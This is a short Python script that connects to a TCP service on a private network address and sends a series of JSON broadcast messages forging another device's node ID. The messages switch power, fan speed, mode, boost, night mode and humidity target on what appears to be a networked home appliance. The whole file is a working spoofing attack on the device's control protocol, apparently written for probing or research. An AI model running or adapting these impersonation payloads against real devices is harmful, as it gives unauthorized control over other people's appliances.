import socket
import json
import time

HOST = "10.77.99.1"
PORT = 5555

def exchange(payload: bytes, label: str, wait: float = 4.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(1.0)
    try:
        s.connect((HOST, PORT))
        print(f"--- {label} ---")
        s.sendall(payload)
        start = time.time()
        while time.time() - start < wait:
            try:
                d = s.recv(4096)
                if d:
                    print(f"[{time.time()-start:.1f}s] recv: {d!r}")
                else:
                    print("closed by peer")
                    break
            except socket.timeout:
                pass
    except Exception as e:
        print(f"ERROR: {e}")
    finally:
        s.close()

# impersonate device in type 3 broadcast (state change from "another unit")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"speed":1}}\x00', "impersonate broadcast speed1")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"speed":5}}\x00', "impersonate broadcast speed5")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"power":0}}\x00', "impersonate broadcast power0")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"power":1}}\x00', "impersonate broadcast power1")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"mode":1}}\x00', "impersonate broadcast mode1")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"boost":1}}\x00', "impersonate broadcast boost")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"night":1}}\x00', "impersonate broadcast night")
exchange(b'{"nodeId":1367035235,"type":3,"dest":0,"from":1367035235,"msg":{"type":3,"hum":50}}\x00', "impersonate broadcast hum50")
